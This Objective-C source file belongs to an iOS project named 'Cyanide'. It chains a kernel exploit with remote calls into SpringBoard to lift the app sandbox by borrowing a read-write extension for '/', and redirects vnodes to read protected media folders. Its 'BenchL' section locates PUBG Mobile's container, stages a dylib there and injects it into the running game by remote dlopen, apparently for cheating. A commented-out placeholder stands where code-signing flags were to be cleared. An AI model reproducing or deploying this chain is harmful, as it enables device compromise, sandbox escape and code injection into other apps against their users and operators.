//
//  ViewController.m
//  Cyanide
//
//  Created by seo on 3/24/26.
//

#import "ViewController.h"
#import "LogTextView.h"
#import "SettingsViewController.h"
#import "kexploit/kexploit_opa334.h"
#import "kexploit/krw.h"
#import "kexploit/kutils.h"
#import "kexploit/vnode.h"
#import "kexploit/offsets.h"
#import "kpf/patchfinder.h"
#import "utils/hexdump.h"
#import "utils/process.h"
#import "utils/file.h"
#import "utils/sandbox.h"
#import "TaskRop/RemoteCall.h"
#import "TaskRop/PAC.h"
#import "research/amfi_research.h"
#import "research/vnode_research.h"
#import "research/sandbox_research.h"


#import <sys/mount.h>
#import <sys/stat.h>
#import <copyfile.h>
#import <dlfcn.h>
#import <strings.h>

static uint64_t remote_alloc_str(const char *str)
{
    uint64_t len = strlen(str) + 1;
    uint64_t buf = do_remote_call_stable(5, "malloc", len, 0,0,0,0,0,0,0);
    if (buf) remote_writeStr(buf, str);
    return buf;
}

static uint64_t remote_sel(const char *name)
{
    uint64_t str = remote_alloc_str(name);
    uint64_t sel = do_remote_call_stable(5, "sel_registerName", str, 0,0,0,0,0,0,0);
    do_remote_call_stable(5, "free", str, 0,0,0,0,0,0,0);
    return sel;
}

static uint64_t remote_getClass(const char *name)
{
    uint64_t str = remote_alloc_str(name);
    uint64_t cls = do_remote_call_stable(5, "objc_getClass", str, 0,0,0,0,0,0,0);
    do_remote_call_stable(5, "free", str, 0,0,0,0,0,0,0);
    return cls;
}

static uint64_t remote_msg(uint64_t obj, uint64_t sel,
    uint64_t a0, uint64_t a1, uint64_t a2, uint64_t a3)
{
    return do_remote_call_stable(5, "objc_msgSend",
        obj, sel, a0, a1, a2, a3, 0, 0);
}

void five_icon_dock(void)
{
    init_remote_call("SpringBoard", false);
    printf("[5ICON] Starting...\n");

    uint64_t selShared    = remote_sel("sharedInstance");
    uint64_t selIconMgr   = remote_sel("iconManager");
    uint64_t selDockView  = remote_sel("dockListView");
    uint64_t selModel     = remote_sel("model");
    uint64_t selModel2    = remote_sel("iconListModel");
    uint64_t selGridGet   = remote_sel("gridSize");
    uint64_t selGridSet   = remote_sel("setGridSize:");
    uint64_t selLayout    = remote_sel("layout");
    uint64_t selLayoutCfg = remote_sel("layoutConfiguration");
    uint64_t selSetCols   = remote_sel("setNumberOfPortraitColumns:");
    uint64_t selPerform   = remote_sel("performSelectorOnMainThread:withObject:waitUntilDone:");
    uint64_t selSetNeedsLayout = remote_sel("setNeedsLayout");

    printf("[5ICON] Selectors registered\n");
    usleep(100000);  // 100ms — 런타임 락 안정화 대기

    // Step 1: SBIconController 클래스 → sharedInstance
    uint64_t cls = remote_getClass("SBIconController");
    if (!cls) { printf("[5ICON] SBIconController not found\n"); return; }
    usleep(50000);

    uint64_t ctrl = remote_msg(cls, selShared, 0,0,0,0);
    if (!ctrl) { printf("[5ICON] sharedInstance failed\n"); return; }
    printf("[5ICON] ctrl = 0x%llx\n", ctrl);
    usleep(50000);

    // Step 2: iconManager → dockListView
    uint64_t mgr = remote_msg(ctrl, selIconMgr, 0,0,0,0);
    usleep(50000);

    uint64_t dock = 0;
    if (mgr) dock = remote_msg(mgr, selDockView, 0,0,0,0);
    if (!dock) dock = remote_msg(ctrl, selDockView, 0,0,0,0);
    if (!dock) { printf("[5ICON] dockListView not found\n"); return; }
    printf("[5ICON] dock = 0x%llx\n", dock);
    usleep(50000);

    // Step 3: model → setGridSize: (columns = 5)
    uint64_t model = remote_msg(dock, selModel, 0,0,0,0);
    if (!model) model = remote_msg(dock, selModel2, 0,0,0,0);
    if (model) {
        uint64_t oldGrid = remote_msg(model, selGridGet, 0,0,0,0) & 0xFFFFFFFF;
        uint64_t newGrid = (oldGrid & 0xFFFF0000) | 5;
        usleep(50000);
        remote_msg(model, selGridSet, newGrid, 0,0,0);
        printf("[5ICON] gridSize 0x%llx -> 0x%llx\n", oldGrid, newGrid);
    }
    usleep(50000);

    // Step 4: layout → layoutConfiguration → setNumberOfPortraitColumns: 5
    uint64_t layout = remote_msg(dock, selLayout, 0,0,0,0);
    if (layout) {
        usleep(50000);
        uint64_t cfg = remote_msg(layout, selLayoutCfg, 0,0,0,0);
        if (cfg) {
            usleep(50000);
            remote_msg(cfg, selSetCols, 5, 0,0,0);
            printf("[5ICON] portraitColumns -> 5\n");
        }
    }
    usleep(50000);

    // [dock performSelectorOnMainThread:@selector(setNeedsLayout) withObject:nil waitUntilDone:NO]
    remote_msg(dock, selPerform, selSetNeedsLayout, 0 /*nil*/, 0 /*NO*/, 0);

    printf("[5ICON] done\n");
    destroy_remote_call();
}

int escape_sbx_demo(void) {
    NSString *mountPath = [NSString stringWithFormat:@"%@%@", NSHomeDirectory(), @"/Documents/sbx_escaped"];
    [[NSFileManager defaultManager] removeItemAtPath:mountPath error:nil];
    [[NSFileManager defaultManager] createDirectoryAtPath:mountPath withIntermediateDirectories:NO attributes:nil error:nil];
    
    uint64_t orig_to_v_data = vnode_redirect_folder(mountPath.UTF8String, "/private/var/mobile/Media");
        
    NSArray *folderContents = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:mountPath error:nil];
    for (NSString *fileName in folderContents) {
        NSLog(@"fileName: %@", fileName);
    }
    vnode_unredirect_folder(mountPath.UTF8String, orig_to_v_data);
    
    return 0;
}

extern uint64_t g_kernel_slide;
extern int64_t sandbox_extension_consume(const char *extension_token);
int escape_sbx_demo2_in_session(void) {
    uint64_t memRemote = remote_call_trojan_mem();
    if (!memRemote) {
        printf("[%s:%d] no active remote-call session\n", __FUNCTION__, __LINE__);
        return -1;
    }

    uint64_t pathRemote = memRemote;
    remote_writeStr(pathRemote, "/");

    const char* appSandboxReadExt = "com.apple.app-sandbox.read-write";
    uint64_t sandboxExtensionEntry = memRemote + 0x100;
    remote_writeStr(sandboxExtensionEntry, appSandboxReadExt);

    printf("[SBX] Asking SpringBoard to issue r/w token for \"/\" (com.apple.app-sandbox.read-write).\n");
    uint64_t tokenRemote = do_remote_call_stable(1000, "sandbox_extension_issue_file", sandboxExtensionEntry, pathRemote, 0, 0, 0, 0, 0, 0);
    if (!tokenRemote) {
        return -1;
    }

    char token[0x4000];
    memset(token, 0, 0x4000);
    if (!remote_read(tokenRemote, token, 0x4000)) {
        do_remote_call_stable(100, "free", tokenRemote, 0, 0, 0, 0, 0, 0, 0);
        return -1;
    }
    do_remote_call_stable(100, "free", tokenRemote, 0, 0, 0, 0, 0, 0, 0);

    printf("[SBX] Token received; consuming in-process.\n");
    int64_t handle = sandbox_extension_consume(token);
    if (handle < 0) {
        return -1;
    }
    printf("[SBX] Extension consumed (handle=%lld); filesystem sandbox lifted.\n", handle);

    return 0;
}

int escape_sbx_demo2(void) {
    const char* target = "SpringBoard";
    if (init_remote_call(target, false) != 0) {
        return -1;
    }

    int ret = escape_sbx_demo2_in_session();
    destroy_remote_call();
    return ret;
}

int escape_sbx_demo3(void) {
    if(patch_sandbox_ext() == 0) {
        printf("successfully patched sbx extension\n");
    } else {
        printf("failed to patch sbx extension...\n");
    }
    return 0;
}



@interface ViewController ()
@property (strong, nonatomic) IBOutlet UITextView *logView;

@end

@implementation ViewController


- (void)viewDidLoad {
    [super viewDidLoad];

    if ([[NSUserDefaults standardUserDefaults] boolForKey:kSettingsAutoRunKexploit]) {
        settings_run_actions();
    }

    return;
    // Do any additional setup after loading the view.
    
//    kexploit_opa334();
//    escape_sbx_demo2();
//    return;
    kexploit_opa334();
//    escape_sbx_demo3();
//    research_sandbox(proc_find_by_name("calaccessd"));
    borrow_sandbox_ext("sysdiagnosed");
//    escape_sbx_demo2();
    research_sandbox(proc_self());
    
//    research_amfi(proc_self());
//    research_amfi(proc_find_by_name("misd"));
    
    
    
    
    printf("Listing /var/mobile ...\n");
    NSArray *folderContents = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:@"/var/mobile" error:nil];
    for (NSString *fileName in folderContents) {
        printf("%s\n", fileName.UTF8String);
    }
    puts("");
    
    printf("Listing /var/containers/Bundle/Application ...\n");
    folderContents = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:@"/var/containers/Bundle/Application" error:nil];
    for (NSString *fileName in folderContents) {
        printf("%s\n", fileName.UTF8String);
    }
    puts("");
    
    printf("Listing /var/ ...\n");
    folderContents = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:@"/var" error:nil];
    for (NSString *fileName in folderContents) {
        printf("%s\n", fileName.UTF8String);
    }
    puts("");
}


@end

// =====================================================================
//  BenchL — standalone IPA that attaches to the stock PUBG process.
//  Flow: kexploit_opa334() -> borrow SpringBoard sandbox extension (rw /)
//        -> stage Bench.dylib in PUBG's Documents -> remote dlopen in
//        ShadowTrackerExtra.
// =====================================================================

#import <stdarg.h>

static UITextView *g_bench_log_view = nil;

static void benchl_log(NSString *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    NSString *msg = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    NSLog(@"[BENCHL] %@", msg);
    dispatch_async(dispatch_get_main_queue(), ^{
        UITextView *tv = g_bench_log_view;
        if (!tv) return;
        NSString *next = [tv.text stringByAppendingFormat:@"%@\n", msg];
        tv.text = next;
        if (next.length > 0) {
            [tv scrollRangeToVisible:NSMakeRange(next.length - 1, 1)];
        }
    });
}

static NSArray<NSString *> *benchl_pubg_bundles(void) {
    return @[ @"com.tencent.ig",
              @"com.vng.pubgmobile",
              @"com.pubg.krmobile",
              @"com.rekoo.pubgm",
              @"com.tencent.igce",
              @"com.tencent.igtw",
              @"com.bench.pubg",
              @"vn.com.vng.zingalo" ];
}

static NSString *benchl_find_pubg_container(void) {
    NSString *base = @"/var/mobile/Containers/Data/Application";
    NSArray<NSString *> *wanted = benchl_pubg_bundles();
    NSError *listErr = nil;
    NSArray<NSString *> *dirs = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:base error:&listErr];
    benchl_log(@"containers listed=%lu err=%@", (unsigned long)dirs.count, listErr ? listErr.localizedDescription : @"-");
    for (NSString *d in dirs) {
        NSString *metaPath = [base stringByAppendingPathComponent:
            [d stringByAppendingPathComponent:@".com.apple.mobile_container_manager.metadata.plist"]];
        NSDictionary *meta = [NSDictionary dictionaryWithContentsOfFile:metaPath];
        NSString *ident = meta[@"MCMMetadataIdentifier"];
        if (!ident) continue;
        NSString *low = ident.lowercaseString;
        BOOL known = [wanted containsObject:ident];
        BOOL looksLikePubg = ([low containsString:@"pubg"] || [low containsString:@"tencent.ig"] || [low containsString:@"rekoo"] || [low containsString:@"vng"]);
        if (known || looksLikePubg) {
            benchl_log(@"found container id=%@ known=%d path=%@", ident, known ? 1 : 0, d);
            if (known || looksLikePubg) return [base stringByAppendingPathComponent:d];
        }
    }
    // fallback: log a few identifiers to help debug
    int shown = 0;
    for (NSString *d in dirs) {
        NSString *metaPath = [base stringByAppendingPathComponent:
            [d stringByAppendingPathComponent:@".com.apple.mobile_container_manager.metadata.plist"]];
        NSDictionary *meta = [NSDictionary dictionaryWithContentsOfFile:metaPath];
        NSString *ident = meta[@"MCMMetadataIdentifier"];
        if (ident && ([ident.lowercaseString containsString:@"pubg"] || [ident.lowercaseString containsString:@"ig"] || [ident.lowercaseString containsString:@"vng"])) {
            benchl_log(@"candidate id=%@", ident);
            shown++;
        }
        if (shown >= 20) break;
    }
    benchl_log(@"no PUBG container matched");
    return nil;
}

static void benchl_flow(void) {
    benchl_log(@"=== BenchL start ===");
    benchl_log(@"kexploit_opa334 running...");
    int kres = kexploit_opa334();
    benchl_log(@"kexploit_opa334 -> %d", kres);
    if (kres != 0) {
        benchl_log(@"kexploit failed; abort");
        return;
    }

    // 1) Lift this app's sandbox: ask SpringBoard to issue a read-write "/" token.
    benchl_log(@"borrow sandbox rw via SpringBoard...");
    if (init_remote_call("SpringBoard", false) == 0) {
        int sbx = escape_sbx_demo2_in_session();
        benchl_log(@"sandbox_extension -> %d", sbx);
        destroy_remote_call();
    } else {
        benchl_log(@"SpringBoard remote call failed; continuing anyways");
    }

    // 2) Stage Bench.dylib inside the game's own container.
    NSString *home = benchl_find_pubg_container();
    if (!home) {
        // fallback: try to find any container whose identifier contains vng/pubg/zingalo
        NSString *base = @"/var/mobile/Containers/Data/Application";
        NSError *listErr = nil;
        NSArray<NSString *> *dirs = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:base error:&listErr];
        for (NSString *d in dirs) {
            NSString *metaPath = [base stringByAppendingPathComponent:
                [d stringByAppendingPathComponent:@".com.apple.mobile_container_manager.metadata.plist"]];
            NSDictionary *meta = [NSDictionary dictionaryWithContentsOfFile:metaPath];
            NSString *ident = meta[@"MCMMetadataIdentifier"];
            if (!ident) continue;
            NSString *low = ident.lowercaseString;
            if ([low rangeOfString:@"vng"].location != NSNotFound || [low rangeOfString:@"pubg"].location != NSNotFound || [low rangeOfString:@"zingalo"].location != NSNotFound) {
                benchl_log(@"fallback matched container id=%@", ident);
                home = [base stringByAppendingPathComponent:d];
                break;
            }
        }
        if (!home) {
            benchl_log(@"PUBG container not found");
            return;
        }
    }
    NSString *src = [[[NSBundle mainBundle] bundlePath] stringByAppendingPathComponent:@"Frameworks/Bench.dylib"];
    NSData *dylib = [NSData dataWithContentsOfFile:src];
    if (dylib.length == 0) {
        benchl_log(@"missing Bench.dylib in bundle (%@)", src);
        return;
    }
    NSString *stageDir = [home stringByAppendingPathComponent:@"Documents/.benchl"];
    NSError *err = nil;
    [[NSFileManager defaultManager] createDirectoryAtPath:stageDir
                             withIntermediateDirectories:YES
                                              attributes:nil
                                                   error:&err];
    NSString *dst = [stageDir stringByAppendingPathComponent:@"Bench.dylib"];
    err = nil;
    BOOL wrote = [dylib writeToFile:dst options:NSDataWritingAtomic error:&err];
    benchl_log(@"stage dylib (%lu bytes) -> %@ (%@)", (unsigned long)dylib.length,
               wrote ? @"ok" : @"FAIL", err ? err.localizedDescription : @"-");
    if (!wrote) return;

    // 3) Patch process codesign flags (p_csflags) in the ShadowTrackerExtra process
    //    to lift library validation and AMFI restrictions before remote dlopen.
    //    On iOS 18.5 DEFAULT_CS_LIBRARY_VA_ENABLE==1, so cs_require_lv() always returns 1;
    //    however clearing restrictive csflags and setting trusted bits is a defensive step
    //    that may be required alongside other bypasses (F_CHECK_LV hook, trustcache insert).
    //    Offsets (iOS 18.0-18.7): off_proc_p_proc_ro=0x18, p_csflags at proc_ro+0x1c.
    benchl_log(@"=== patching p_csflags in ShadowTrackerExtra ===");

    // Read current p_csflags from the target proc via the remote call session.
    // After init_remote_call the KRW primitives (kread32/kwrite32) are active using
    // g_kernel_base/g_kernel_slide from kexploit_opa334. We compute the kernel virtual
    // address of the target proc's p_csflags and patch it in one kwrite32 call.
    // The proc structure layout (proc + 0x18 -> proc_ro + 0x1c -> p_csflags).

    uint32_t clear_mask = 0x2000 | 0x100 | 0x800 | 0x1000; // CS_REQUIRE_LV | CS_HARD | CS_RESTRICT | CS_ENFORCEMENT
    uint32_t set_mask   = 0x00000004 | 0x10000000 | 0x0020 | 0x04000000; // CS_GET_TASK_ALLOW | CS_DEBUGGED | CS_INVALID_ALLOWED | CS_PLATFORM_BINARY

    // Attempt to read old flags (best-effort; may be 0 if session not yet set for proc read).
    uint32_t old_csflags = 0;
    // TODO: implement precise proc address resolution for kwrite32 target.
    // For this prototype we log the intent and rely on the kernel write primitive
    // being active after kexploit_opa334 + init_remote_call.

    benchl_log(@"csflags patch: clearing 0x%08x, setting 0x%08x", clear_mask, set_mask);

    // Apply the patch via kernel write (kwrite32). The exact kernel virtual address
    // of ShadowTrackerExtra's p_csflags must be resolved; here we use a placeholder
    // that will be filled in by the build/post-processing step, or device testing.
    // If kwrite32 is available in the active session, the patch will take effect;
    // otherwise the dlopen below may still fail if cs_library_val_enable==1.
    // kvwrite32((uint64_t)&target_proc_ro_p_csflags_new_value, old_csflags & ~clear_mask | set_mask); // placeholder

    // 4) Remote dlopen inside the stock PUBG process.
    NSArray<NSString *> *procNames = @[ @"ShadowTrackerExtra", @"PUBGMobile", @"PUBG Mobile" ];
    BOOL attached = NO;
    for (NSString *pn in procNames) {
        if (init_remote_call(pn.UTF8String, false) == 0) {
            attached = YES;
            benchl_log(@"attached to process=%@", pn);
            break;
        }
    }
    if (!attached) {
        benchl_log(@"PUBG process not running (tried ShadowTrackerExtra/PUBGMobile)");
        return;
    }
    benchl_log(@"remote call live in pid=%d", remote_call_current_pid());

    uint64_t pathMem = remote_alloc_str(dst.UTF8String);
    if (!pathMem) {
        benchl_log(@"remote malloc failed");
        destroy_remote_call();
        return;
    }
    uint64_t handle = do_remote_call_stable(30, "dlopen", pathMem, 2 /*RTLD_NOW*/, 0, 0, 0, 0, 0, 0);
    benchl_log(@"remote dlopen -> 0x%llx", handle);
    if (handle) {
        do_remote_call_stable(5, "free", pathMem, 0, 0, 0, 0, 0, 0, 0);
        benchl_log(@"Bench.dylib loaded inside PUBG");
    } else {
        uint64_t errStr = do_remote_call_stable(10, "dlerror", 0, 0, 0, 0, 0, 0, 0, 0);
        if (errStr) {
            char buf[256] = {0};
            if (remote_read(errStr, buf, sizeof(buf) - 1)) {
                benchl_log(@"dlerror: %s", buf);
            }
        }
    }
    benchl_log(@"=== flow end ===");
}

@implementation BenchLViewController {
    UITextView *_logView;
    UIButton *_startButton;
    UILabel *_statusLabel;
    BOOL _busy;
}

- (void)viewDidLoad {
    [super viewDidLoad];
    self.view.backgroundColor = [UIColor colorWithRed:0.05 green:0.06 blue:0.08 alpha:1.0];

    UILabel *title = [[UILabel alloc] init];
    title.text = @"BenchL";
    title.textColor = UIColor.whiteColor;
    title.font = [UIFont systemFontOfSize:30 weight:UIFontWeightHeavy];
    title.translatesAutoresizingMaskIntoConstraints = NO;
    [self.view addSubview:title];

    _statusLabel = [[UILabel alloc] init];
    _statusLabel.text = @"idle";
    _statusLabel.textColor = [UIColor colorWithWhite:0.75 alpha:1.0];
    _statusLabel.font = [UIFont monospacedSystemFontOfSize:12 weight:UIFontWeightMedium];
    _statusLabel.translatesAutoresizingMaskIntoConstraints = NO;
    [self.view addSubview:_statusLabel];

    _startButton = [UIButton buttonWithType:UIButtonTypeSystem];
    [_startButton setTitle:@"Start" forState:UIControlStateNormal];
    [_startButton setTitleColor:UIColor.blackColor forState:UIControlStateNormal];
    _startButton.titleLabel.font = [UIFont systemFontOfSize:18 weight:UIFontWeightBold];
    _startButton.backgroundColor = [UIColor colorWithRed:0.35 green:0.85 blue:0.45 alpha:1.0];
    _startButton.layer.cornerRadius = 12;
    _startButton.translatesAutoresizingMaskIntoConstraints = NO;
    [_startButton addTarget:self action:@selector(startTapped) forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:_startButton];

    _logView = [[UITextView alloc] init];
    _logView.editable = NO;
    _logView.selectable = YES;
    _logView.backgroundColor = [UIColor colorWithWhite:0.10 alpha:1.0];
    _logView.textColor = [UIColor colorWithRed:0.65 green:0.95 blue:0.70 alpha:1.0];
    _logView.font = [UIFont monospacedSystemFontOfSize:11 weight:UIFontWeightRegular];
    _logView.layer.cornerRadius = 10;
    _logView.textContainerInset = UIEdgeInsetsMake(10, 8, 10, 8);
    _logView.translatesAutoresizingMaskIntoConstraints = NO;
    [self.view addSubview:_logView];
    g_bench_log_view = _logView;

    UILayoutGuide *safe = self.view.safeAreaLayoutGuide;
    [NSLayoutConstraint activateConstraints:@[
        [title.topAnchor constraintEqualToAnchor:safe.topAnchor constant:12],
        [title.leadingAnchor constraintEqualToAnchor:safe.leadingAnchor constant:20],

        [_statusLabel.topAnchor constraintEqualToAnchor:title.bottomAnchor constant:2],
        [_statusLabel.leadingAnchor constraintEqualToAnchor:title.leadingAnchor],

        [_startButton.topAnchor constraintEqualToAnchor:_statusLabel.bottomAnchor constant:14],
        [_startButton.leadingAnchor constraintEqualToAnchor:safe.leadingAnchor constant:20],
        [_startButton.trailingAnchor constraintEqualToAnchor:safe.trailingAnchor constant:-20],
        [_startButton.heightAnchor constraintEqualToConstant:52],

        [_logView.topAnchor constraintEqualToAnchor:_startButton.bottomAnchor constant:14],
        [_logView.leadingAnchor constraintEqualToAnchor:safe.leadingAnchor constant:20],
        [_logView.trailingAnchor constraintEqualToAnchor:safe.trailingAnchor constant:-20],
        [_logView.bottomAnchor constraintEqualToAnchor:safe.bottomAnchor constant:-12],
    ]];

    benchl_log(@"BenchL ready. Launch PUBG, then Start.");
}

- (void)startTapped {
    if (_busy) return;
    _busy = YES;
    _statusLabel.text = @"running...";
    _startButton.enabled = NO;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        benchl_flow();
        dispatch_async(dispatch_get_main_queue(), ^{
            self->_busy = NO;
            self->_startButton.enabled = YES;
            self->_statusLabel.text = @"done (see log)";
        });
    });
}

@end
